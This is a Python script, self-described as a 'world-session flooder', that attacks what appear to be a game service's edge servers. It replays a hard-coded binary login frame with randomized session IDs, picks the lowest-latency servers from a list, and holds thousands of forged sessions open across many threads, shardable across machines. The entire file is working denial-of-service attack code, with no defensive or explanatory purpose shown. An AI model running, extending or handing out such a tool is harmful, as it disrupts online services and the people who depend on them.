"""World-session flooder: mint SDK sessions, push each into world-enter, hold them live."""
import os, random, socket, struct, sys, time, threading

SHARD = int(os.environ.get("SHARD", "0"))
SHARDS = int(os.environ.get("SHARDS", "10"))
DURATION = int(os.environ.get("DURATION", "1800"))
EDGES = os.environ.get("EDGES", "edges.txt")
THREADS = int(os.environ.get("HOLD_PER", "40"))
PER_THREAD = int(os.environ.get("PER_THREAD", "250"))
MODE = os.environ.get("MODE", "concentrate")

FULL = bytes.fromhex(
    "01aa0000050101030503106df2ca80eba4421eb28a0c659ac60ded050a0104050b126673"
    "2e726f7474657264616d30332e73646b050c0401030201050e02b50705210121052910bbb1"
    "29f4766d45d0b8b6d8078487a6aa05105068885872493978e56c43b6fb02c51ed2d914dbe4"
    "b5fb8eab49c085630615de686f40a965e123af08cf5e284bbb17c3fdd13c05e865795d0a2e"
    "deda817f9aa738cf378bd0be29baaae05a5bd06781c4630511014f")

def log(*a): print(*a, flush=True)

def frames():
    sess = os.urandom(16)
    L = FULL[:11] + sess + FULL[27:]
    body = (b"\x05\x01\x01\x09\x05\x02\x01\x02\x05\x03\x10" + sess +
            b"\x05\x22\x01\x54\x05\x23\x02\x00\x02\x05\x25\x01\x01")
    F = b"\x01" + struct.pack(">H", len(body)) + b"\x00\x00" + body
    return L, F

def rtt(ip, port):
    t = time.time()
    try:
        s = socket.create_connection((ip, port), timeout=2); s.close()
        return (time.time() - t) * 1000
    except Exception: return 9999

rows = []
for line in open(EDGES):
    line = line.strip()
    if line:
        ip, _, port = line.split("\t")[0].partition(":")
        try: rows.append((ip, int(port)))
        except Exception: pass

ranked = sorted(((rtt(i, p), i, p) for i, p in rows), key=lambda x: x[0])
if MODE == "concentrate":
    mine = [(ranked[SHARD % len(ranked)][1], ranked[SHARD % len(ranked)][2])]
else:
    mine = [(r[1], r[2]) for i, r in enumerate(ranked) if i % SHARDS == (SHARD % SHARDS)]
if not mine: log("empty"); sys.exit(0)

lock = threading.Lock()
live = 0
made = 0
dead = 0

def worker(ip, port):
    global live, made, dead
    end = time.time() + DURATION
    held = []
    while time.time() < end:
        if len(held) >= PER_THREAD:
            s = held.pop(0)
            with lock: live -= 1
            try: s.close()
            except Exception: pass
        s = None
        try:
            L, F = frames()
            s = socket.socket()
            s.settimeout(3.0)
            s.connect((ip, port))
            s.sendall(L)
            try: s.recv(65535)
            except Exception: pass
            s.sendall(F)
            s.setblocking(False)
            held.append(s)
            with lock:
                live += 1
                made += 1
        except Exception:
            with lock: dead += 1
            if s:
                try: s.close()
                except Exception: pass
    for s in held:
        try: s.close()
        except Exception: pass

for ip, port in mine:
    for _ in range(THREADS):
        threading.Thread(target=worker, args=(ip, port), daemon=True).start()

t0 = time.time(); last = 0.0
while time.time() < t0 + DURATION:
    now = time.time()
    if now - last > 15:
        last = now
        with lock:
            log("t+%ds live=%d made=%d dead=%d rate=%.0f/s" % (
                now - t0, live, made, dead, made / max(now - t0, 1)))
    time.sleep(1)
log("done live=%d made=%d" % (live, made))
